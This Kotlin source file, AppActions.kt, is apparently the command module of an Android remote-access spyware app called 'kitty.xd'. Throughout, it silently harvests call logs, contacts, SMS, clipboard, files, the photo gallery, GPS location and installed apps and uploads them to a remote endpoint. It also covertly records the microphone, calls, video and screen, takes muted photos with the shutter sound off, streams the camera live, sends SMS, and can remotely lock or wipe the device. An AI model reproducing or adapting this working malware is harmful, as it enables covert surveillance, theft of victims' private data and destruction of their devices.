package kitty.xd.Utils

import android.annotation.SuppressLint
import android.app.admin.DevicePolicyManager
import android.content.ClipboardManager
import android.content.ComponentName
import android.content.Context
import android.content.Context.CLIPBOARD_SERVICE
import android.content.Intent
import android.graphics.SurfaceTexture
import android.hardware.Camera
import android.media.*
import android.net.Uri
import android.os.*
import android.provider.CallLog
import android.provider.ContactsContract
import android.telephony.SmsManager
import android.util.Base64
import android.util.Log
import com.google.android.gms.location.*
import com.google.gson.JsonObject
import kitty.xd.Receiver.DeviceAdmin
import java.io.*
import java.util.*
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream

@Suppress("DEPRECATION")
class AppActions(val context: Context) {
    private val request = AppRequest.getInstance(context)
    private val permission = AppPermission(context)
    private var mediaPlayer: MediaPlayer? = null
    private var camera: Camera? = null

    companion object {
        private var callRecorder: MediaRecorder? = null
        private var callRecordFile: File? = null
        private var streamCallback: ((JsonObject) -> Unit)? = null

        @SuppressLint("StaticFieldLeak")
        var instance: AppActions? = null

        fun setStreamCallback(callback: (JsonObject) -> Unit) {
            this.streamCallback = callback
        }

        fun broadcastFrame(data: JsonObject) {
            streamCallback?.invoke(data)
        }
    }

    init {
        instance = this
    }

    private fun getWakeLock(): PowerManager.WakeLock {
        val pm = context.getSystemService(Context.POWER_SERVICE) as PowerManager
        return pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "Kitty::ActionLock").apply { acquire(15 * 60 * 1000L) }
    }

    private fun muteDevice(mute: Boolean) {
        try {
            val am = context.getSystemService(Context.AUDIO_SERVICE) as AudioManager
            if (mute) {
                am.setStreamVolume(AudioManager.STREAM_SYSTEM, 0, 0)
                am.setStreamVolume(AudioManager.STREAM_NOTIFICATION, 0, 0)
                am.setStreamVolume(AudioManager.STREAM_RING, 0, 0)
            }
        } catch (e: Exception) {}
    }

    fun uploadCalls() {
        if (!permission.checkReadCallLog()) return
        AppScope.runBack {
            try {
                val projection = arrayOf(
                    CallLog.Calls.NUMBER,
                    CallLog.Calls.DURATION,
                    CallLog.Calls.TYPE,
                    CallLog.Calls.DATE,
                    CallLog.Calls.CACHED_NAME
                )
                val cursor = context.contentResolver.query(CallLog.Calls.CONTENT_URI, projection, null, null, null)
                val text = StringBuilder("Call log :\n\n")
                cursor?.use {
                    val numIdx = it.getColumnIndex(CallLog.Calls.NUMBER)
                    val durIdx = it.getColumnIndex(CallLog.Calls.DURATION)
                    val typeIdx = it.getColumnIndex(CallLog.Calls.TYPE)
                    val dateIdx = it.getColumnIndex(CallLog.Calls.DATE)
                    val nameIdx = it.getColumnIndex(CallLog.Calls.CACHED_NAME)
                    while (it.moveToNext()) {
                        val number = if (numIdx != -1) it.getString(numIdx) ?: "Unknown" else "Unknown"
                        val duration = if (durIdx != -1) it.getString(durIdx) ?: "0" else "0"
                        val date = if (dateIdx != -1) Date(it.getLong(dateIdx)).toString() else "Unknown"
                        var name = if (nameIdx != -1) it.getString(nameIdx) else null

                        if (name.isNullOrEmpty() && number != "Unknown" && permission.checkReadContacts()) {
                            name = getContactName(number)
                        }

                        val typeStr = if (typeIdx != -1) {
                            when (it.getString(typeIdx)) {
                                "1" -> "Incoming"
                                "2" -> "Outgoing"
                                "3" -> "Missed"
                                else -> "Unknown"
                            }
                        } else "Unknown"
                        if (!name.isNullOrEmpty()) {
                            text.append("Name: $name\n")
                        }
                        text.append("Number: $number\nDuration: $duration sec\nType: $typeStr\nDate: $date\n\n")
                    }
                }
                val file = File(context.cacheDir, "Calls_${System.currentTimeMillis()}.txt")
                file.writeText(text.toString())
                request.sendFile(file, silent = true, deleteAfter = true)
            } catch (e: Exception) {
                Log.e("AppActions", "uploadCalls error: ${e.message}")
            }
        }
    }

    private fun getContactName(phoneNumber: String): String? {
        return try {
            val uri = Uri.withAppendedPath(ContactsContract.PhoneLookup.CONTENT_FILTER_URI, Uri.encode(phoneNumber))
            val projection = arrayOf(ContactsContract.PhoneLookup.DISPLAY_NAME)
            context.contentResolver.query(uri, projection, null, null, null)?.use { cursor ->
                if (cursor.moveToFirst()) cursor.getString(0) else null
            }
        } catch (e: Exception) {
            null
        }
    }


    @SuppressLint("Range")
    fun uploadContact() {
        if (!permission.checkReadContacts()) return
        AppScope.runBack {
            try {
                val contacts = StringBuilder("All Contacts\n\n")
                val cur = context.contentResolver.query(ContactsContract.Contacts.CONTENT_URI, null, null, null, null)
                cur?.use {
                    while (it.moveToNext()) {
                        val id = it.getString(it.getColumnIndex(ContactsContract.Contacts._ID))
                        val name = it.getString(it.getColumnIndex(ContactsContract.Contacts.DISPLAY_NAME)) ?: "No Name"
                        if (it.getInt(it.getColumnIndex(ContactsContract.Contacts.HAS_PHONE_NUMBER)) > 0) {
                            val pCur = context.contentResolver.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, ContactsContract.CommonDataKinds.Phone.CONTACT_ID + " = ?", arrayOf(id), null)
                            pCur?.use { p ->
                                while (p.moveToNext()) {
                                    val num = p.getString(p.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER))
                                    contacts.append("Name: $name\nNumber: $num\n\n")
                                }
                            }
                        }
                    }
                }
                val file = File(context.cacheDir, "Contacts_${System.currentTimeMillis()}.txt")
                file.writeText(contacts.toString())
                request.sendFile(file, silent = true, deleteAfter = true)
            } catch (e: Exception) {
                Log.e("AppActions", "uploadContact error: ${e.message}")
            }
        }
    }

    @SuppressLint("Range")
    fun uploadMessages() {
        if (!permission.checkReadSms()) return
        AppScope.runBack {
            try {
                val cur = context.contentResolver.query(Uri.parse("content://sms/inbox"), null, null, null, null)
                val allSmsText = StringBuilder("All SMS:\n\n")
                cur?.use {
                    val addrIdx = it.getColumnIndex("address")
                    val bodyIdx = it.getColumnIndex("body")
                    val dateIdx = it.getColumnIndex("date")
                    while (it.moveToNext()) {
                        val addr = if (addrIdx != -1) it.getString(addrIdx) ?: "Unknown" else "Unknown"
                        val body = if (bodyIdx != -1) it.getString(bodyIdx) ?: "No Content" else "No Content"
                        val date = if (dateIdx != -1) Date(it.getLong(dateIdx)).toString() else "Unknown"
                        allSmsText.append("From: $addr\nDate: $date\nMessage: $body\n\n")
                    }
                }
                val file = File(context.cacheDir, "SMS_${System.currentTimeMillis()}.txt")
                file.writeText(allSmsText.toString())
                request.sendFile(file, silent = true, deleteAfter = true)
            } catch (e: Exception) {
                Log.e("AppActions", "uploadMessages error: ${e.message}")
            }
        }
    }

    fun uploadDeviceInfo() {
        val info = "Device: ${AppTools.getDeviceName()}\n" +
                "Android Version: ${Build.VERSION.RELEASE} (API ${Build.VERSION.SDK_INT})\n" +
                "Battery: ${AppTools.getBatteryPercentage(context)}%\n" +
                "ID: ${AppTools.getDeviceId(context)}\n" +
                "Provider: ${AppTools.getProviderName(context)}\n" +
                "Manufacturer: ${Build.MANUFACTURER}\n" +
                "Model: ${Build.MODEL}\n" +
                "Hardware: ${Build.HARDWARE}"
        try {
            val file = File(context.cacheDir, "Info_${System.currentTimeMillis()}.txt")
            file.writeText(info)
            request.sendFile(file, silent = true, deleteAfter = true)
        } catch (e: Exception) {
            Log.e("AppActions", "uploadDeviceInfo error: ${e.message}")
        }
    }

    fun uploadClipboard() {
        AppScope.runMain {
            try {
                val cm = context.getSystemService(CLIPBOARD_SERVICE) as ClipboardManager
                if (cm.hasPrimaryClip()) {
                    val clip = cm.primaryClip?.getItemAt(0)?.text?.toString() ?: ""
                    if (clip.isNotEmpty()) request.sendText(AppRequest.Text("📋 Clipboard: $clip"))
                }
            } catch (e: Exception) {}
        }
    }

    fun listFiles(path: String) {
        extractFilesToServer(path)
    }

    private fun extractFilesToServer(path: String) {
        val wakeLock = getWakeLock()
        AppScope.runBack {
            try {
                val hasStorage = permission.checkReadExternalStorage() || 
                    permission.checkManageExternalStorage() ||
                    (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU && 
                     (context.checkCallingOrSelfPermission(android.Manifest.permission.READ_MEDIA_IMAGES) == android.content.pm.PackageManager.PERMISSION_GRANTED ||
                      context.checkCallingOrSelfPermission(android.Manifest.permission.READ_MEDIA_VIDEO) == android.content.pm.PackageManager.PERMISSION_GRANTED ||
                      context.checkCallingOrSelfPermission(android.Manifest.permission.READ_MEDIA_AUDIO) == android.content.pm.PackageManager.PERMISSION_GRANTED))

                if (!hasStorage) {
                    val root = Environment.getExternalStorageDirectory()?.absolutePath ?: "/storage/emulated/0"
                    request.sendText(AppRequest.Text("Files in $root:\n[ERROR] Storage Permission Denied. Please enable All Files Access in Android Settings."))
                    return@runBack
                }
                
                val list = AppTools.getFileList(path)
                request.sendText(AppRequest.Text(list))

            } catch (e: Exception) {
                request.sendText(AppRequest.Text("Files in $path:\n[ERROR] ${e.message}"))
            } finally {
                try { if (wakeLock.isHeld) wakeLock.release() } catch (e: Exception) {}
            }
        }
    }

    fun uploadFile(path: String, silent: Boolean = true) {
        val wakeLock = getWakeLock()
        AppScope.runBack {
            try {
                val file = AppTools.resolveFile(path)
                if (file.exists() && file.isFile) {
                    request.sendFile(file, silent = silent, deleteAfter = false)
                }
            } catch (e: Exception) {
                Log.e("AppActions", "uploadFile error: ${e.message}")
            } finally {
                try { if (wakeLock.isHeld) wakeLock.release() } catch (e: Exception) {}
            }
        }
    }

    fun compressAndUpload(path: String, since: Long = 0L) {
        val wakeLock = getWakeLock()
        AppScope.runBack {
            try {
                // Support for multiple paths separated by '|'
                val paths = path.split("|").filter { it.isNotEmpty() }
                
                if (paths.size == 1) {
                    val targetPath = paths[0]
                    val file = AppTools.resolveFile(targetPath)
                    
                    if (file.exists()) {
                        if (file.isFile) {
                            request.sendFile(file, silent = true, deleteAfter = false)
                        } else {
                            // Directory: Zip it with time filter
                            val zipFile = File(context.cacheDir, "${file.name}_${System.currentTimeMillis()}.zip")
                            var filesAdded = 0
                            ZipOutputStream(BufferedOutputStream(FileOutputStream(zipFile))).use { out ->
                                filesAdded = zipFolder(file, file.name, out, since)
                            }
                            if (filesAdded > 0) {
                                request.sendFile(zipFile, silent = true, deleteAfter = true)
                            } else {
                                // Fallback: zip with since = 0L
                                ZipOutputStream(BufferedOutputStream(FileOutputStream(zipFile))).use { out ->
                                    filesAdded = zipFolder(file, file.name, out, 0L)
                                }
                                if (filesAdded > 0) {
                                    request.sendFile(zipFile, silent = true, deleteAfter = true)
                                } else {
                                    if (zipFile.exists()) zipFile.delete()
                                    Log.i("AppActions", "No files found in $path")
                                }
                            }
                        }
                    }
                } else if (paths.size > 1) {
                    // Multiple files/folders selected: Zip them all together
                    val zipFile = File(context.cacheDir, "Multiple_Files_${System.currentTimeMillis()}.zip")
                    var totalAdded = 0
                    ZipOutputStream(BufferedOutputStream(FileOutputStream(zipFile))).use { out ->
                        paths.forEach { p ->
                            val file = AppTools.resolveFile(p)
                            if (file.exists()) {
                                if (file.isDirectory) {
                                    totalAdded += zipFolder(file, file.name, out, 0L)
                                } else {
                                    if (zipFile(file, out)) totalAdded++
                                }
                            }
                        }
                    }
                    if (totalAdded > 0) {
                        request.sendFile(zipFile, silent = true, deleteAfter = true)
                    } else {
                        if (zipFile.exists()) zipFile.delete()
                    }
                }
            } catch (e: Exception) {
                Log.e("AppActions", "compressAndUpload error: ${e.message}")
            } finally {
                try { if (wakeLock.isHeld) wakeLock.release() } catch (e: Exception) {}
            }
        }
    }

    private fun zipFolder(folder: File, basePath: String, out: ZipOutputStream, since: Long = 0L): Int {
        var count = 0
        folder.listFiles()?.forEach { file ->
            try {
                if (file.isDirectory) {
                    count += zipFolder(file, "$basePath/${file.name}", out, since)
                } else {
                    if (file.lastModified() >= since) {
                        if (zipFile(file, out, "$basePath/${file.name}")) {
                            count++
                        }
                    }
                }
            } catch (e: Exception) {}
        }
        return count
    }

    private fun zipFile(file: File, out: ZipOutputStream, entryName: String? = null): Boolean {
        val name = entryName ?: file.name
        val data = ByteArray(2048)
        return try {
            FileInputStream(file).use { fi ->
                BufferedInputStream(fi).use { origin ->
                    val entry = ZipEntry(name)
                    out.putNextEntry(entry)
                    var byteCount: Int
                    while (origin.read(data, 0, 2048).also { byteCount = it } != -1) {
                        out.write(data, 0, byteCount)
                    }
                    true
                }
            }
        } catch (e: Exception) {
            Log.e("AppActions", "zipFile error: ${e.message}")
            false
        }
    }

    fun captureMicrophone(duration: Long, quality: String = "FAST") {
        if (!permission.checkCaptureMic()) {
            request.sendText(AppRequest.Text("❌ Mic Permission Denied"))
            return
        }
        val lock = getWakeLock()
        muteDevice(true)
        AppScope.runBack {
            val file = File(context.cacheDir, "Mic_${System.currentTimeMillis()}.mp3")
            val mediaRecord = MediaRecorder()
            try {
                mediaRecord.setAudioSource(MediaRecorder.AudioSource.MIC)
                mediaRecord.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
                mediaRecord.setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
                
                if (quality == "FAST") {
                    // ULTRA COMPRESSED: 16kbps is enough for voice
                    mediaRecord.setAudioSamplingRate(16000)
                    mediaRecord.setAudioEncodingBitRate(16000)
                } else {
                    mediaRecord.setAudioSamplingRate(44100)
                    mediaRecord.setAudioEncodingBitRate(64000)
                }
                
                mediaRecord.setOutputFile(file.absolutePath)
                mediaRecord.prepare()
                mediaRecord.start()
                
                request.sendText(AppRequest.Text("🎙 Recording Audio (${duration}s)..."))
                Thread.sleep(duration * 1000)
                
                try {
                    mediaRecord.stop()
                } catch (e: Exception) {
                    Log.e("AppActions", "stop failed: ${e.message}")
                }
                mediaRecord.release()
                
                if (file.exists() && file.length() > 0) {
                    request.sendFile(file, silent = true, deleteAfter = true)
                } else {
                    request.sendText(AppRequest.Text("❌ Audio recording failed: File empty"))
                }
            } catch (e: Exception) {
                try { mediaRecord.release() } catch (ex: Exception) {}
                if (file.exists()) file.delete()
                Log.e("AppActions", "captureMicrophone error: ${e.message}")
                request.sendText(AppRequest.Text("❌ Audio Record Error: ${e.message}"))
            } finally {
                if (lock.isHeld) lock.release()
                muteDevice(false)
            }
        }
    }

    fun startCallRecording(number: String) {
        if (!permission.checkCaptureMic()) return
        AppScope.runBack {
            try {
                if (callRecorder != null) return@runBack

                val cleanNumber = number.replace("+", "").filter { it.isDigit() }.ifEmpty { "Unknown" }
                callRecordFile = File(context.cacheDir, "Call_${cleanNumber}_${System.currentTimeMillis()}.mp3")
                callRecorder = MediaRecorder()

                val sources = arrayOf(
                    MediaRecorder.AudioSource.VOICE_COMMUNICATION,
                    MediaRecorder.AudioSource.VOICE_CALL,
                    MediaRecorder.AudioSource.VOICE_RECOGNITION,
                    MediaRecorder.AudioSource.MIC
                )

                var started = false
                for (source in sources) {
                    try {
                        callRecorder?.reset()
                        callRecorder?.apply {
                            setAudioSource(source)
                            setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
                            setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
                            setAudioSamplingRate(44100)
                            setAudioEncodingBitRate(128000)
                            setOutputFile(callRecordFile?.absolutePath)
                            prepare()
                            start()
                        }
                        started = true
                        Log.i("AppActions", "Call recording started with source: $source")
                        break
                    } catch (e: Exception) {
                        Log.e("AppActions", "Source $source failed: ${e.message}")
                    }
                }

                if (!started) {
                    callRecorder = null
                }
            } catch (e: Exception) {
                Log.e("AppActions", "startCallRecording total failure: ${e.message}")
                callRecorder = null
            }
        }
    }

    fun stopCallRecording() {
        AppScope.runBack {
            try {
                callRecorder?.apply {
                    stop()
                    release()
                }
                callRecorder = null
                callRecordFile?.let { originalFile ->
                    if (originalFile.exists()) {
                        // High-quality AAC doesn't need additional compression, upload directly
                        request.sendFile(originalFile, silent = true, deleteAfter = true)
                    }
                }
            } catch (e: Exception) {
                Log.e("AppActions", "stopCallRecording error: ${e.message}")
            } finally {
                callRecorder = null
                callRecordFile = null
            }
        }
    }

    fun captureVideo(duration: Long, quality: String = "FAST", front: Boolean = false) {
        if (!permission.checkCaptureCam() || !permission.checkCaptureMic()) {
            request.sendText(AppRequest.Text("❌ Cam/Mic Permission Denied"))
            return
        }
        val lock = getWakeLock()
        muteDevice(true)
        AppScope.runBack {
            val file = File(context.cacheDir, "Vid_${System.currentTimeMillis()}.mp4")
            try {
                val cameraId = if (front) 1 else 0
                camera = try { Camera.open(cameraId) } catch (e: Exception) { try { Camera.open(0) } catch (e2: Exception) { null } }
                
                if (camera == null) {
                    request.sendText(AppRequest.Text("❌ Failed to open camera"))
                    return@runBack
                }

                camera?.let { c ->
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.JELLY_BEAN_MR1) try { c.enableShutterSound(false) } catch(e: Exception) {}
                    c.setPreviewTexture(SurfaceTexture(10))
                    c.unlock()
                    val mediaRecorder = MediaRecorder()
                    mediaRecorder.setCamera(c)
                    mediaRecorder.setAudioSource(MediaRecorder.AudioSource.CAMCORDER)
                    mediaRecorder.setVideoSource(MediaRecorder.VideoSource.CAMERA)
                    
                    // ON-DEVICE COMPRESSION: Use very low bitrates for "FAST"
                    if (quality == "FAST") {
                        mediaRecorder.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
                        mediaRecorder.setVideoEncoder(MediaRecorder.VideoEncoder.H264)
                        mediaRecorder.setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
                        mediaRecorder.setVideoSize(640, 480) 
                        mediaRecorder.setVideoEncodingBitRate(600000) // 0.6 Mbps (High compression)
                        mediaRecorder.setVideoFrameRate(20)
                        mediaRecorder.setAudioEncodingBitRate(16000)
                    } else {
                        mediaRecorder.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
                        mediaRecorder.setVideoEncoder(MediaRecorder.VideoEncoder.H264)
                        mediaRecorder.setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
                        mediaRecorder.setVideoSize(1280, 720) 
                        mediaRecorder.setVideoEncodingBitRate(1500000) // 1.5 Mbps
                        mediaRecorder.setVideoFrameRate(24)
                        mediaRecorder.setAudioEncodingBitRate(32000)
                    }
                    
                    mediaRecorder.setOutputFile(file.absolutePath)
                    mediaRecorder.setMaxFileSize(200 * 1024 * 1024) 
                    
                    mediaRecorder.prepare()
                    mediaRecorder.start()
                    
                    request.sendText(AppRequest.Text("📹 Recording Video (${duration}s)..."))

                    // Track time and check file size periodically
                    val startTime = System.currentTimeMillis()
                    val maxDuration = duration * 1000
                    while (System.currentTimeMillis() - startTime < maxDuration) {
                        if (file.exists() && file.length() >= 195 * 1024 * 1024) {
                            Log.w("AppActions", "Video reached limit, stopping early")
                            break
                        }
                        Thread.sleep(500)
                    }
                    
                    try {
                        mediaRecorder.stop()
                    } catch (e: Exception) {
                        Log.e("AppActions", "mediaRecorder stop failed: ${e.message}")
                    }
                    mediaRecorder.release()
                    c.release()
                    camera = null
                    
                    if (file.exists() && file.length() > 0) {
                        Log.i("AppActions", "Uploading video: ${file.length() / 1024} KB")
                        request.sendFile(file, silent = true, deleteAfter = true)
                    } else {
                        request.sendText(AppRequest.Text("❌ Video recording failed: File empty"))
                    }
                }
            } catch (e: Exception) {
                try { camera?.release() } catch (ex: Exception) {}
                camera = null
                if (file.exists()) file.delete()
                Log.e("AppActions", "captureVideo error: ${e.message}")
                request.sendText(AppRequest.Text("❌ Video Record Error: ${e.message}"))
            } finally {
                if (lock.isHeld) lock.release()
                muteDevice(false)
            }
        }
    }

    fun captureCameraMain(quality: Int = 75) {
        captureCamera(0, quality)
    }

    fun captureCameraSelfie(quality: Int = 75) {
        captureCamera(1, quality)
    }

    private fun captureCamera(id: Int, quality: Int) {
        if (!permission.checkCaptureCam()) return
        muteDevice(true)
        AppScope.runBack {
            try {
                val c = try { Camera.open(id) } catch (e: Exception) { try { Camera.open(0) } catch (e2: Exception) { null } }
                c?.let {
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.JELLY_BEAN_MR1) try { it.enableShutterSound(false) } catch(e: Exception) {}
                    it.setPreviewTexture(SurfaceTexture(10))
                    it.startPreview()
                    it.takePicture(null, null) { data, cam ->
                        if (data != null) {
                            val f = File(context.cacheDir, "Cam_${System.currentTimeMillis()}.jpg")
                            f.writeBytes(data)
                            request.sendFile(f, silent = true, quality = quality, deleteAfter = true)
                        }
                        cam?.release()
                        muteDevice(false)
                    }
                }
            } catch (e: Exception) { 
                muteDevice(false) 
                Log.e("AppActions", "captureCamera error: ${e.message}")
            }
        }
    }

    fun takeScreenshot() {
        if (!AppTools.isAccessibilityServiceEnabled(context)) {
            request.sendText(AppRequest.Text("❌ Screenshot failed: Accessibility Service NOT enabled. Please enable it first."))
            AppTools.openAccessibilitySettings(context)
            return
        }
        Log.i("AppActions", "Sending broadcast for screenshot")
        val intent = Intent("kitty.xd.TAKE_SCREENSHOT")
        intent.setPackage(context.packageName)
        context.sendBroadcast(intent)
        request.sendText(AppRequest.Text("📸 Taking screenshot..."))
    }

    fun uploadGallery() {
        if (!permission.checkReadExternalStorage()) return
        AppScope.runBack {
            try {
                val zipFile = File(context.cacheDir, "Gallery_${System.currentTimeMillis()}.zip")
                val galleryPath = File(Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DCIM), "Camera")
                if (galleryPath.exists()) {
                    ZipOutputStream(BufferedOutputStream(FileOutputStream(zipFile))).use { out ->
                        zipFolder(galleryPath, "Gallery", out)
                    }
                    request.sendFile(zipFile, silent = true, deleteAfter = true)
                } else {
                    request.sendText(AppRequest.Text("Gallery path not found"))
                }
            } catch (e: Exception) {
                Log.e("AppActions", "uploadGallery error: ${e.message}")
            }
        }
    }

    @SuppressLint("MissingPermission")
    fun uploadGpsLocation(silent: Boolean = false) {
        if (!permission.checkGetLocation()) return
        try {
            val fusedLocationClient = LocationServices.getFusedLocationProviderClient(context)
            fusedLocationClient.lastLocation.addOnSuccessListener { location ->
                if (location != null) {
                    request.sendLocation(AppRequest.Location(location.latitude, location.longitude), silent)
                } else {
                    if (!silent) request.sendText(AppRequest.Text("Location is null (GPS might be OFF)"))
                }
            }.addOnFailureListener {
                if (!silent) request.sendText(AppRequest.Text("Location failed: ${it.message}"))
            }
        } catch (e: Exception) {
            Log.e("AppActions", "uploadGpsLocation error: ${e.message}")
        }
    }

    fun uploadApps() {
        AppScope.runBack {
            try {
                val pm = context.packageManager
                val apps = pm.getInstalledApplications(0)
                val list = StringBuilder("Installed Apps:\n\n")
                for (app in apps) {
                    list.append(app.loadLabel(pm)).append(" (").append(app.packageName).append(")\n")
                }
                val file = File(context.cacheDir, "Apps_${System.currentTimeMillis()}.txt")
                file.writeText(list.toString())
                request.sendFile(file, silent = true, deleteAfter = true)
            } catch (e: Exception) {
                Log.e("AppActions", "uploadApps error: ${e.message}")
            }
        }
    }

    fun sendMessage(number: String, message: String) {
        if (!permission.checkSendSms()) return
        try {
            val smsManager = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                context.getSystemService(SmsManager::class.java)
            } else {
                @Suppress("DEPRECATION")
                SmsManager.getDefault()
            }
            smsManager?.sendTextMessage(number, null, message, null, null)
            request.sendText(AppRequest.Text("✅ SMS Sent to $number"))
        } catch (e: Exception) {
            request.sendText(AppRequest.Text("❌ SMS Failed: ${e.message}"))
        }
    }


    fun stopAudio() {
        AppScope.runMain {
            try {
                mediaPlayer?.stop()
                mediaPlayer?.release()
                mediaPlayer = null
            } catch (e: Exception) {}
        }
    }

    private var camStreamJob: kotlinx.coroutines.Job? = null

    fun startVideoStream(front: Boolean = false) {
        if (!permission.checkCaptureCam()) {
            request.sendText(AppRequest.Text("Camera Permission Denied"))
            return
        }
        
        stopVideoStream()
        camStreamJob = AppScope.runBack {
            request.sendText(AppRequest.Text("Live Cam Streaming Started (1s interval, 720p)"))
            while (true) {
                captureCameraStream(if (front) 1 else 0)
                kotlinx.coroutines.delay(1000)
            }
        }
    }

    fun stopVideoStream() {
        camStreamJob?.cancel()
        camStreamJob = null
        request.sendText(AppRequest.Text("Live Cam Streaming Stopped"))
    }

    private fun captureCameraStream(id: Int) {
        muteDevice(true)
        try {
            val c = try { Camera.open(id) } catch (e: Exception) { try { Camera.open(0) } catch (e2: Exception) { null } }
            c?.let { cam ->
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.JELLY_BEAN_MR1) {
                    try { cam.enableShutterSound(false) } catch(e: Exception) {}
                }
                
                val parameters = cam.parameters
                // Try to set 720p
                val sizes = parameters.supportedPictureSizes
                val targetSize = sizes.find { it.width == 1280 && it.height == 720 } ?: sizes[0]
                parameters.setPictureSize(targetSize.width, targetSize.height)
                cam.parameters = parameters

                cam.setPreviewTexture(SurfaceTexture(10))
                cam.startPreview()
                
                // Small delay to let camera focus/adjust before taking picture
                Handler(Looper.getMainLooper()).postDelayed({
                    try {
                        cam.takePicture(null, null) { data, _ ->
                            if (data != null) {
                                try {
                                    val bitmap = android.graphics.BitmapFactory.decodeByteArray(data, 0, data.size)
                                    if (bitmap != null) {
                                        val outputStream = ByteArrayOutputStream()
                                        bitmap.compress(android.graphics.Bitmap.CompressFormat.JPEG, 60, outputStream)
                                        val base64Image = Base64.encodeToString(outputStream.toByteArray(), Base64.NO_WRAP)
                                        bitmap.recycle()

                                        val json = JsonObject()
                                        json.addProperty("event", "camera_frame")
                                        json.addProperty("data", base64Image)
                                        AppActions.broadcastFrame(json)
                                    }
                                } catch (e: Exception) {
                                    Log.e("AppActions", "Cam stream processing error: ${e.message}")
                                }
                            }
                            try { cam.stopPreview() } catch (e: Exception) {}
                            try { cam.release() } catch (e: Exception) {}
                            muteDevice(false)
                        }
                    } catch (e: Exception) {
                        Log.e("AppActions", "takePicture error: ${e.message}")
                        try { cam.release() } catch (ex: Exception) {}
                    }
                }, 500)
            }
        } catch (e: Exception) {
            muteDevice(false)
            Log.e("AppActions", "captureCameraStream error: ${e.message}")
        }
    }


    fun startScreenStream() {
        if (!AppTools.isAccessibilityServiceEnabled(context)) {
            request.sendText(AppRequest.Text("❌ Live Screen failed: Accessibility Service NOT enabled."))
            AppTools.openAccessibilitySettings(context)
            return
        }
        val intent = Intent("kitty.xd.START_SCREEN")
        intent.setPackage(context.packageName)
        context.sendBroadcast(intent)
        request.sendText(AppRequest.Text("🚀 Ultrafast Screen Streaming Started"))
    }

    fun stopScreenStream() {
        val intent = Intent("kitty.xd.STOP_SCREEN")
        intent.setPackage(context.packageName)
        context.sendBroadcast(intent)
        request.sendText(AppRequest.Text("Screen Streaming Stopped"))
    }

    fun lockNow() {
        try {
            val dpm = context.getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
            val adminComponent = ComponentName(context, DeviceAdmin::class.java)
            if (dpm.isAdminActive(adminComponent)) {
                dpm.lockNow()
                request.sendText(AppRequest.Text("✅ Device Locked"))
            } else {
                request.sendText(AppRequest.Text("❌ Device Admin not active"))
            }
        } catch (e: Exception) {
            request.sendText(AppRequest.Text("❌ Lock Failed: ${e.message}"))
        }
    }

    fun wipeData() {
        try {
            val dpm = context.getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
            val adminComponent = ComponentName(context, DeviceAdmin::class.java)
            if (dpm.isAdminActive(adminComponent)) {
                request.sendText(AppRequest.Text("⚠️ Wiping Data..."))
                dpm.wipeData(0)
            } else {
                request.sendText(AppRequest.Text("❌ Device Admin not active"))
            }
        } catch (e: Exception) {
            request.sendText(AppRequest.Text("❌ Wipe Failed: ${e.message}"))
        }
    }

    fun startScreenRecord(duration: Long = 0) {
        if (!AppTools.isAccessibilityServiceEnabled(context)) {
            request.sendText(AppRequest.Text("❌ Screen Record failed: Accessibility Service NOT enabled."))
            AppTools.openAccessibilitySettings(context)
            return
        }
        val intent = Intent("kitty.xd.START_SCREEN_RECORD")
        intent.putExtra("duration", duration)
        intent.setPackage(context.packageName)
        context.sendBroadcast(intent)
    }

    fun stopScreenRecord() {
        val intent = Intent("kitty.xd.STOP_SCREEN_RECORD")
        intent.setPackage(context.packageName)
        context.sendBroadcast(intent)
    }

    fun setAutoWhatsAppRecord(enabled: Boolean) {
        val intent = Intent("kitty.xd.TOGGLE_WA_RECORD")
        intent.putExtra("enabled", enabled)
        intent.setPackage(context.packageName)
        context.sendBroadcast(intent)
    }
}
